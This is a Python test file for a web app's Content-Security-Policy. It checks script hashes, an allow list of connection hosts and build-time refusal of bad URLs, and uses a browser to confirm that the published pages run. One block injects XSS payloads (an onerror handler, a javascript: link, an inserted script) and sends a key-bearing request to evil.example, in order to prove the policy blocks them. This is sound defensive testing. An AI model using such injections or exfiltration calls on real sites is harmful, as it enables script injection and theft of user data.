# #47: every built page carries a Content-Security-Policy, so HTML that slips past esc() cannot run a script or send the
# notebook's key anywhere: only the page's own script (by hash) runs, and it talks only to the listed places.
import base64, hashlib, os, re, shutil, subprocess, sys, tempfile
from harness import page, ok, done
import testcsp
testcsp.strict = True   # the published policy as it is: the app itself must not need eval

def read(name): return open("../build/" + name, encoding="utf8").read()
def policy(html):
    m = re.findall(r'<meta http-equiv="Content-Security-Policy" content="([^"]*)">', html)
    if len(m) != 1: return {}
    return {d.split()[0]: d.split()[1:] for d in m[0].split(";") if d.strip()}

for name in ("stage_full.html", "site_full.html", "demo_full.html", "beta_full.html", "trial_full.html"):
    html = read(name); p = policy(html)
    ok(bool(p), name + ": one policy")
    if not p: continue
    ok(html.index("Content-Security-Policy") < html.index("<style"), name + ": the policy comes before anything it governs")
    scripts = re.findall(r"<script>(.*?)</script>", html, re.S)
    look = re.findall(r'<script id="look">(.*?)</script>', html, re.S)   # the small one at the top, that puts light or dark on the page before it is drawn
    sha = ["'sha256-%s'" % base64.b64encode(hashlib.sha256(s.encode()).digest()).decode() for s in look + scripts]
    ok(len(scripts) == len(look) == 1 and html.count("<script") == html.count("<script>") + 1 and [x for x in p.get("script-src", []) if "sha" in x] == sha, name + ": the hashes of its own two scripts, and no other")
    ok(html.index('<script id="look">') < html.index("<link rel=\"stylesheet\""), name + ": the look does not wait for the font")
    ok(not {"'unsafe-inline'", "'unsafe-eval'", "*", "https:"} & set(p.get("script-src", [])), name + ": nothing else may run")
    ok(p.get("default-src") == ["'none'"] and p.get("base-uri") == ["'none'"] and p.get("form-action") == ["'none'"], name + ": closed by default")
    con = p.get("connect-src", [])
    ok(not {"*", "https:"} & set(con), name + ": no open connect-src")
    want = {"'self'", "https://api.github.com", "https://script.google.com", "https://script.googleusercontent.com", "https://generativelanguage.googleapis.com", "https://openrouter.ai", "https://www.youtube.com", "https://open.spotify.com"} - ({"https://api.github.com"} if name == "trial_full.html" else set())
    ok(set(con) == want | ({"https://example-project.supabase.co"} if name in ("stage_full.html", "beta_full.html") else set()), name + ": exactly the places the app uses, Supabase only where the build was given a project, GitHub not in the trial copy: %s" % con)

# the policy's Supabase address comes from a secret typed by hand: a stray space, newline or path must not silently drop it
import csp
con = lambda u: csp.template('<script>const SB_URL="%s",X=1;</script>' % u).split("connect-src ")[1].split(";")[0].split()
for u in ("https://abc.supabase.co/", "https://abc.supabase.co\\n", " https://abc.supabase.co "):
    ok("https://abc.supabase.co" in con(u), "the Supabase address is found in %r" % u)
def refused(page):
    try: csp.template(page); return False
    except SystemExit: return True
for u in ("abc.supabase.co", "https://abc.supabase.co/rest/v1", "https://supabase.com/dashboard/project/abc", "http://abc.supabase.co", "https://abc.supabase.co?x=1"):
    ok(refused('<script>const SB_URL="%s",X=1;</script>' % u), "%s stops the build: nobody could sign in" % u)
ok(not refused('<script>const SB_URL="http://127.0.0.1:54321",X=1;</script>'), "a local Supabase is fine")
ok(refused('<script>const SL_URL="https://example.org/s";</script>') and refused('<script>const DEMO_AI_URL="https://example.org/s";</script>'),
   "a script link on a host the policy does not list stops the build")
try: csp.template('<script>const SL_URL="https://example.org/s";</script>'); why = ""
except SystemExit as e: why = str(e)
ok("APPSCRIPT_SLEEP_URL" in why and "https://script.google.com/" in why, "and the message names the secret to correct: " + why)
def hashes(page):
    try: return csp.script_hash(page).count("'sha256-")
    except SystemExit: return 0
ok((hashes('<script id="look">1</script><script>2</script>'), hashes('<script id="look">1</script><script id="look">1</script><script>2</script>'), hashes("<script>2</script><script>3</script>")) == (2, 0, 0), "a third script stops the build")
ok(not refused('<script>const SL_URL="";const DEMO_AI_URL="https://script.google.com/macros/s/x/exec";</script>'), "an Apps Script link or none is fine")

for name in ("stage_full.html", "site_full.html", "demo_full.html", "beta_full.html", "trial_full.html"):
    js = re.findall(r"<script>(.*?)</script>", read(name), re.S)[0]
    ok(not re.search(r"(?<![\w.])eval\(|new Function\(", js), name + ": no eval in the app")

# the deploy check must notice a page whose script the browser refuses
root = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
site = tempfile.mkdtemp()
for f in os.listdir(root + "/src/pwa/test"): shutil.copy(root + "/src/pwa/test/" + f, site)
shutil.copy(root + "/src/pwa/sw.js", site)
shutil.copytree(root + "/src/vendor", site + "/vendor", dirs_exist_ok=True)
subprocess.run([sys.executable, root + "/scripts/build_share.py", site + "/c/index.html"], check=True, capture_output=True)
def smoke(html):
    open(site + "/index.html", "w", encoding="utf8").write(html)
    return subprocess.run([sys.executable, root + "/tests/site_smoke.py", site, "preview"], capture_output=True, text=True)
r = smoke(read("trial_full.html")); ok(r.returncode == 0, "the smoke check passes a good page " + r.stdout[-300:])
r = smoke(re.sub(r"'sha256-[^']*'", "'sha256-AAAA'", read("trial_full.html"))); ok(r.returncode == 1, "and fails a page whose script is refused " + r.stdout[-300:])

# the published bytes in a browser, untouched: the tests' copy, the trial copy and the beta's login screen
from playwright.sync_api import sync_playwright
import fontmock
with sync_playwright() as p:
    b = p.chromium.launch()
    for name, first in (("stage_full.html", "#view"), ("trial_full.html", ".task >> nth=0"), ("beta_full.html", "#bt-email")):
        ctx = b.new_context(); fontmock.install(ctx)
        html = read(name)
        ctx.route("https://site.test/**", lambda r: r.fulfill(status=200, content_type="text/html; charset=utf-8", body=html))
        pg = ctx.new_page(); seen = []
        pg.on("console", lambda m: seen.append(m.text[:200]) if "Content Security Policy" in m.text else None)
        pg.goto("https://site.test/"); pg.wait_for_timeout(1200)
        ok(pg.locator(first).count() == 1 and not seen, "%s runs as published %s" % (name, seen[:2]))
        ctx.close()
    b.close()

SEE = "window.csp=[];addEventListener('securitypolicyviolation',e=>csp.push(e.violatedDirective+' '+e.blockedURI))"
with page(init=SEE) as pg:
    for v in ("today", "upcoming", "all", "clients", "proj", "notes", "content", "journal", "habits", "money", "focus", "week", "settings"):
        pg.tab(v)
    ok(pg.evaluate("csp") == [], "the app's own screens break no rule: %s" % pg.evaluate("csp"))
    pg.csp_expected = True   # from here on the refusals are the point; anywhere else the harness fails a test on one
    out = []
    pg.context.route("https://evil.example/**", lambda r: (out.append(r.request.url), r.fulfill(status=200, body="x", headers={"access-control-allow-origin": "*"})))
    pg.evaluate("""()=>{const d=document.createElement('div');document.body.appendChild(d);
      d.innerHTML='<img src="data:image/png;base64,x" onerror="window.pwn1=1"><a id="jsl" href="javascript:window.pwn2=1">x</a>';
      document.getElementById('jsl').click();
      const s=document.createElement('script');s.textContent='window.pwn3=1';d.appendChild(s);
      const i=new Image();i.src='https://evil.example/pixel?k=1';d.appendChild(i)}""")
    sent = pg.evaluate("fetch('https://evil.example/?k=1').then(()=>'sent',()=>'blocked')")
    pg.wait_for_timeout(300)
    ok(pg.evaluate("[window.pwn1,window.pwn2,window.pwn3].every(x=>x===undefined)"), "injected handlers, links and scripts do not run")
    ok(sent == "blocked" and out == [], "nothing leaves for a place that is not listed: %s" % out)

# a real Word file under the published policy: mammoth is fetched by its pinned address and hash, and needs no eval. A viewer the browser does not have is said
S = os.path.dirname(os.path.abspath(__file__))
with page(init=SEE) as pg:
    pg.evaluate("goView('files')"); pg.set_input_files("#f-up2", [S + "/sample.docx", S + "/sample.pdf"])
    def shows(js):   # wait_for_function needs eval, which this policy refuses
        for _ in range(80):
            if pg.evaluate(js): return True
            pg.wait_for_timeout(100)
        return False
    shows("lib.length===2"); fid = lambda t: pg.evaluate("t=>lib.find(x=>x.type===t).id", t)
    pg.evaluate("id=>fOpenLib(id)", fid("docx")); ok(shows("!!document.querySelector('.rd-doc p,.rd-doc h1')"), "a Word file opens under the published policy")
    pg.evaluate("Object.defineProperty(navigator,'pdfViewerEnabled',{get:()=>true,configurable:true})")   # the headless browser of the tests has no viewer
    pg.evaluate("id=>fOpenLib(id)", fid("pdf")); ok(shows("!!document.querySelector('iframe.rd-pdf')"), "a PDF has its frame")
    pg.evaluate("Object.defineProperty(navigator,'pdfViewerEnabled',{get:()=>false,configurable:true})"); pg.evaluate("id=>fOpenLib(id)", fid("pdf"))
    ok(shows("!document.querySelector('iframe.rd-pdf')&&/نزّل/.test(document.querySelector('.rd-body').innerText)"), "a browser with no PDF viewer: it says to download the file, not a broken frame: " + pg.inner_text(".rd-body")[:80])
    ok(pg.evaluate("csp") == [], "nothing was refused: %s" % pg.evaluate("csp"))
    pg.evaluate("()=>{blobGet=()=>Promise.reject(new Error('no network'))}")
    pg.evaluate("id=>fOpenLib(id)", fid("docx")); ok(shows("/مقدرتش أفتح الملف/.test(document.querySelector('.rd-body').innerText)"), "a file that cannot be opened is said, not «opening» for ever: " + pg.inner_text(".rd-body")[:60])

done()
